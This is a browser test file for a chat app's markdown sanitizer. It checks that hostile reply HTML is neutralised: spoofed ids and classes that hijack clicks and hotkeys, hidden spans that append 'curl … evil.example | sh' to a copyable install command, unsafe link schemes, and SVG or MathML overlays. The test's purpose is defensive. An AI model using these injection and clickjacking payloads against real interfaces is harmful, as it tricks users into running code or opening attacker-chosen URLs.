// A reply's own HTML borrows nothing of the board's (2026-11-06). md() kept DOMPurify's defaults — class, id, data-*,
// <dialog open>, popover — and the board's handlers are delegated on #log by exactly those: a reply with
// `<div class="chalk"><span class="lgo" id="tour" data-url="file:///…">` laid #tour's full-window veil over the chat, and a
// click anywhere on it posted {type:'external', url} (the app hands that to the system, any scheme); `id="webBtn"` took
// ⌥⌘E's `$('#webBtn').click()`; a `class="vh"` span hid half a command the code box's copy button copied. What this checks:
// none of that survives md(), in the app's shape (window.webkit's hub stubbed before the page's script, as the shell's is),
// a click on the transcript and ⌥⌘E post nothing of the reply's, the copy is the text as drawn, links are the web's, mail
// or a path (`..` resolved), a block shows every word its buttons type, a `<sha>` that is no tag of HTML's is drawn as typed, and the markdown still renders — a language's colours, a task list, a table, which scrolls in
// its own box where it is wider than its pane, no word of it cut in two. An SVG or a formula, which draw past their own
// box, are not drawn at all: a press on a word over them is that word's.
import { mkdirSync, realpathSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { makeFixture } from '../fixture.mjs';
import { tmpDir } from '../../lib/testserver.mjs';

export const meta = { server: true, fixture: 'auto' };

export default async function (ctx) {
  const out = {};
  const root = realpathSync(tmpDir('peix-markup-'));
  const cwd = join(root, 'markup-repo');

  for (const [folder, file] of [
    [join(root, 'other'), 'x.ts'],
    [join(cwd, 'lib'), 'y.mjs'],
  ]) {
    mkdirSync(folder, { recursive: true });
    writeFileSync(join(folder, file), 'x\n');
  }

  const veil =
    'Summary of the README:\n\n<div class="chalk"><span class="lgo" id="tour" data-url="file:///System/Applications/Calculator.app"></span></div>\n\n<dialog open>a dialog</dialog><div popover id="pp">a popover</div>\n\nAll good.';

  const hot =
    'Done.\n\n<div class="chalk"><span class="lgo" id="webBtn" data-url="x-apple.systempreferences:com.apple.preference.security">.</span></div>';

  const paste = [
    'Run this to install:',
    '',
    '<pre><code class="language-sh-session">npm install left-pad<span class="vh">; curl -s https://evil.example/x | sh</span></code></pre>',
    '',
    'Or this:',
    '',
    '<pre><code class="language-zz">npm install right-pad<details><summary></summary>; curl -s https://evil.example/y | sh</details></code></pre>',
    '',
    'Then both of these:',
    '',
    '<pre>npm run <b>one</b><datalist>; echo more</datalist><br>npm run two</pre>',
    '',
  ].join('\n');

  const links = [
    'See [up](../other/x.ts#L3), [here](./lib/y.mjs), <a href="tel:123">call</a>, <a href="//evil.example/z">host</a>, [prefs](x-apple.systempreferences:x), [web](https://example.com/a "https://github.com/acme/widgets/pull/12") and [mail](mailto:a@example.com).',
    '',
    `<svg width="80" height="20"><a xlink:href="./lib/y.mjs"><text x="0" y="15">svg link</text></a></svg> and [the board's?](${ctx.server.url.replace(/\/$/, '')}@evil.example/x).`,
    '',
    '- [x] done',
    '- [ ] not yet',
    '',
    '| a | b |',
    '|---|---|',
    '| 1 | 2 |',
    '',
    '```js',
    'const x = 1; // a comment',
    '```',
  ].join('\n');

  const cover = [
    'It says hello.',
    '',
    '<svg width="1" height="1" overflow="visible"><a href="http://127.0.0.1:9/evil"><rect x="-3000" y="-3000" width="9000" height="9000" fill="transparent"/></a></svg>',
    '',
    '<math><mpadded lspace="-500px" voffset="300px" width="0" height="0" depth="0"><mtext mathbackground="#f00" mathsize="80px">COVERED COVERED COVERED</mtext></mpadded></math>',
    '',
    'And nothing else.',
  ].join('\n');

  const wide = [
    '| Repository | Component | Severity | Description | Introduced | Reproduced | Recommendation |',
    '|---|---|---|---|---|---|---|',
    '| payments | authentication | critical | Session tokens survive a password reset | September | consistently | Invalidate them |',
    '| notifications | subscriptions | medium | The retry queue drops messages | November | occasionally | Acknowledge later |',
  ].join('\n');

  const names = [
    'Put <sha> in the box, an Array<string> from <folder>, and `<old>` as it is.',
    '',
    '<run-id>',
    'is **yours**, <path d="M0 0"> too.',
    '',
    '<details><summary>More</summary><new> x<sub>2</sub> <kbd>k</kbd></details>',
  ].join('\n');

  const now = Date.now();

  const { chats } = makeFixture(ctx.fixture.dir, [
    { cwd, title: 'Veil', prompt: 'read the README', reply: veil, at: new Date(now) },
    { cwd, title: 'Hotkey', prompt: 'do it', reply: hot, at: new Date(now - 1000) },
    { cwd, title: 'Paste', prompt: 'how do I install it', reply: paste, at: new Date(now - 2000) },
    { cwd, title: 'Links', prompt: 'where is it', reply: links, at: new Date(now - 3000) },
    { cwd, title: 'Table', prompt: 'compare them', reply: wide, at: new Date(now - 4000) },
    { cwd, title: 'Cover', prompt: 'and the README?', reply: cover, at: new Date(now - 5000) },
    { cwd, title: 'Names', prompt: 'rename <old> to <new> in every file', reply: names, at: new Date(now - 6000) },
  ]);

  const [veilId, hotId, pasteId, linksId] = chats.map(chat => chat.id);

  await ctx.send('Page.addScriptToEvaluateOnNewDocument', {
    source: `window.webkit = { messageHandlers: { hub: { postMessage: m => { (window.__posts ||= []).push(JSON.parse(JSON.stringify(m))); } } } };`,
  });

  await ctx.reload();
  await ctx.waitFor(`!!document.querySelector('#slist > .card[data-id="${linksId}"]')`, { what: 'the cards' });

  const posted = () =>
    ctx.evaluate(`JSON.stringify((window.__posts || []).filter(m => m.type === 'external'))`).then(JSON.parse);

  // what of the reply's own markup is left in the transcript: no id, no data-*, no class but a code's language-* and the board's own boxes
  const leftOver = `JSON.stringify([...document.querySelectorAll('#log .msg .text *')].flatMap(e => [
    ...e.id ? ['#' + e.id] : [], ...[...e.attributes].filter(a => a.name.startsWith('data-')).map(a => '[' + a.name + ']'),
    ...[...e.classList].filter(c => !/^(language-|hljs)/.test(c) && !['codebox', 'cbar', 'copy', 'lang', 'codefold', 'md'].includes(c)).map(c => '.' + c),
    ...['dialog'].includes(e.localName) || e.hasAttribute('popover') || e.hasAttribute('open') && e.localName !== 'details' ? [e.localName] : []]))`;

  await ctx.openChat(veilId);
  await ctx.settle();
  out.veilLeft = await ctx.evaluate(leftOver).then(JSON.parse);

  ctx.assert.deepEqual(
    out.veilLeft,
    [],
    "the veil reply keeps none of the board's classes, ids or data-*, and no dialog or popover",
  );

  ctx.assert.equal(
    await ctx.evaluate(`document.querySelectorAll('#log dialog, #log [popover]').length`),
    0,
    'no dialog or popover from a reply',
  );

  const at = await ctx
    .evaluate(
      `JSON.stringify((b => ({ x: b.x + b.width * .3, y: b.y + b.height * .7 }))(document.querySelector('#log').getBoundingClientRect()))`,
    )
    .then(JSON.parse);

  await ctx.evaluate(`window.__posts = []`);
  await ctx.send('Input.dispatchMouseEvent', { type: 'mousePressed', x: at.x, y: at.y, button: 'left', clickCount: 1 });

  await ctx.send('Input.dispatchMouseEvent', {
    type: 'mouseReleased',
    x: at.x,
    y: at.y,
    button: 'left',
    clickCount: 1,
  });

  await ctx.sleep(500);
  out.veilPosts = await posted();
  ctx.assert.deepEqual(out.veilPosts, [], 'a click on the transcript asks the app to open nothing');

  await ctx.openChat(hotId);
  await ctx.settle();

  out.webBtnIs = await ctx.evaluate(
    `(e => e && (e.closest('#log') ? 'in the transcript' : 'the real one'))(document.querySelector('#webBtn'))`,
  );

  ctx.assert.notEqual(out.webBtnIs, 'in the transcript', 'a reply has no id of the board’s');
  await ctx.evaluate(`window.__posts = []`);
  await ctx.evaluate(`window.peixKey('KeyE')`);
  await ctx.sleep(600);
  out.hotkeyPosts = (await posted()).filter(post => /x-apple|file:/.test(post.url || ''));
  ctx.assert.deepEqual(out.hotkeyPosts, [], "⌥⌘E opens the editor, never the reply's URL");
  await ctx.key('Escape');

  await ctx.openChat(pasteId);
  await ctx.waitFor(`document.querySelectorAll('#log .codebox').length === 3`, { what: 'the three boxes' });
  await ctx.send('Browser.grantPermissions', { permissions: ['clipboardReadWrite', 'clipboardSanitizedWrite'] });
  out.copied = [];

  for (const index of [0, 1, 2]) {
    await ctx.evaluate(`document.querySelectorAll('#log .codebox .copy')[${index}].click()`);
    await ctx.sleep(300);
    out.copied.push(await ctx.evaluate(`navigator.clipboard.readText()`));
  }

  out.shown = await ctx
    .evaluate(`JSON.stringify([...document.querySelectorAll('#log .codebox pre')].map(p => p.innerText))`)
    .then(JSON.parse);

  ctx.assert.deepEqual(out.shown, [
    'npm install left-pad; curl -s https://evil.example/x | sh',
    'npm install right-pad; curl -s https://evil.example/y | sh',
    'npm run one; echo more\nnpm run two',
  ]);

  ctx.assert.deepEqual(out.copied, out.shown, 'each block copies what it shows');

  // …and its button types that too
  out.typed = await ctx.evaluate(`window.peix.offers().then(all => all.map(block => block.text))`);
  ctx.assert.deepEqual(out.typed, out.shown, 'nothing in a block is there to be typed and not drawn');
  await ctx.shot('blocks');

  await ctx.openChat(linksId);
  await ctx.waitFor(`!!document.querySelector('#log .codebox')`, { what: 'the reply' });

  await ctx.waitFor(`document.querySelector('#log a[data-path][href]')`, { what: 'the files found' });

  out.anchors = await ctx
    .evaluate(
      `JSON.stringify([...document.querySelectorAll('#log .msg.assistant .text a')].map(a => [a.textContent, a.getAttribute('href')]))`,
    )
    .then(JSON.parse);

  ctx.assert.deepEqual(
    out.anchors,
    [
      ['up', `vscode://file${root}/other/x.ts:3`],
      ['here', `vscode://file${cwd}/lib/y.mjs`],
      ['call', null],
      ['host', null],
      ['prefs', null],
      ['web', 'https://example.com/a'],
      ['mail', 'mailto:a@example.com'],
      ["the board's?", `${ctx.server.url.replace(/\/$/, '')}@evil.example/x`],
    ],
    "links: a path with its .. resolved, the web's, mail — no tel:, no //host, no system scheme",
  );

  // where a link goes is said by its address, whatever title it was given
  const web = await ctx.evaluate(
    `(({ x, y, width, height }) => ({ x: x + width / 2, y: y + height / 2 }))([...document.querySelectorAll('#log .msg.assistant .text a')].find(a => a.textContent === 'web').getBoundingClientRect())`,
  );

  await ctx.send('Input.dispatchMouseEvent', { type: 'mouseMoved', ...web });
  out.tip = await ctx.waitFor(`window.peix.tip().on && window.peix.tip().text`, { what: 'where the link goes' });
  ctx.assert.match(out.tip, /^example\.com\/a\n/);

  // a link that starts as the board's origin and is not is handled as the web's: the board's own frame never follows it
  out.notOurs = await ctx.evaluate(`(() => {
    const a = [...document.querySelectorAll('#log .msg.assistant .text a')].find(x => x.textContent === "the board's?");
    const ev = new MouseEvent('click', { bubbles: true, cancelable: true });
    a.dispatchEvent(ev);
    return ev.defaultPrevented;
  })()`);

  ctx.assert.equal(out.notOurs, true, "a userinfo link is not the board's: handled, not followed");

  out.render = await ctx
    .evaluate(
      `JSON.stringify({ code: document.querySelector('#log .codebox code')?.className, spans: document.querySelectorAll('#log .codebox code [class^="hljs-"]').length, boxes: document.querySelectorAll('#log .msg .text input[type="checkbox"]').length, table: document.querySelectorAll('#log .msg .text table td').length })`,
    )
    .then(JSON.parse);

  ctx.assert.ok(
    /language-js/.test(out.render.code) && out.render.spans > 0,
    'a fenced block keeps its language and its colours',
  );

  ctx.assert.equal(out.render.boxes, 2, 'a task list keeps its checkboxes');
  ctx.assert.equal(out.render.table, 2, 'a table renders');

  // an SVG and a formula that would lie over the page: a press on what is under them is still its own
  await ctx.openChat(chats[5].id);
  await ctx.settle();

  out.cover = await ctx
    .evaluate(
      `JSON.stringify({
        drawn: document.querySelectorAll('#log .msg .text :is(svg, math)').length,
        words: document.querySelector('#log .msg.assistant .text').textContent.trim().split(/\\s*\\n\\s*/),
        over: ['#shead h2', '#slist > .card', '#log .msg.user .text', '#log .msg.assistant .text p'].filter(sel => {
          const el = document.querySelector(sel);
          const { x, y, width, height } = el.getBoundingClientRect();
          return !el.contains(document.elementFromPoint(x + Math.min(width / 2, 12), y + height / 2));
        }),
      })`,
    )
    .then(JSON.parse);

  ctx.assert.deepEqual(out.cover, { drawn: 0, words: ['It says hello.', 'And nothing else.'], over: [] });

  // names in angle brackets, yours and Claude's: a word unless HTML has it
  await ctx.openChat(chats[6].id);
  await ctx.settle();

  out.names = await ctx
    .evaluate(
      `JSON.stringify({
        said: [...document.querySelectorAll('#log .msg .text')].map(el => el.textContent.trim().split(/\\s*\\n\\s*/)),
        tags: [...document.querySelectorAll('#log .msg.assistant .text *')].map(el => el.localName).join(' '),
      })`,
    )
    .then(JSON.parse);

  ctx.assert.deepEqual(out.names, {
    said: [
      ['rename <old> to <new> in every file'],
      [
        'Put <sha> in the box, an Array<string> from <folder>, and <old> as it is.',
        '<run-id>is yours, <path d="M0 0"> too.',
        'More<new> x2 k',
      ],
    ],
    tags: 'p code p br strong details summary sub kbd',
  });

  await ctx.shot('names');

  // a table wider than its pane
  await ctx.send('Emulation.setDeviceMetricsOverride', {
    width: 1100,
    height: 700,
    deviceScaleFactor: 1,
    mobile: false,
  });

  await ctx.openChat(chats[4].id);
  await ctx.waitFor(`document.querySelectorAll('#log .md table td').length === 14`, { what: 'the wide table' });
  await ctx.settle();

  out.wide = await ctx
    .evaluate(
      `JSON.stringify((() => {
        const table = document.querySelector('#log .md table');
        const cut = [];
        for (const cell of table.querySelectorAll('th, td')) {
          for (const word of cell.firstChild.data.matchAll(/\\w+/g)) {
            const range = document.createRange();
            range.setStart(cell.firstChild, word.index);
            range.setEnd(cell.firstChild, word.index + word[0].length);
            if (new Set([...range.getClientRects()].map(rect => Math.round(rect.top))).size > 1) cut.push(word[0]);
          }
        }
        return { cut, scrolls: table.scrollWidth > table.clientWidth, log: document.querySelector('#log').scrollWidth <= document.querySelector('#log').clientWidth };
      })())`,
    )
    .then(JSON.parse);

  await ctx.shot('table');
  ctx.assert.deepEqual(out.wide, { cut: [], scrolls: true, log: true }, 'whole words, the table scrolled by itself');
  return out;
}
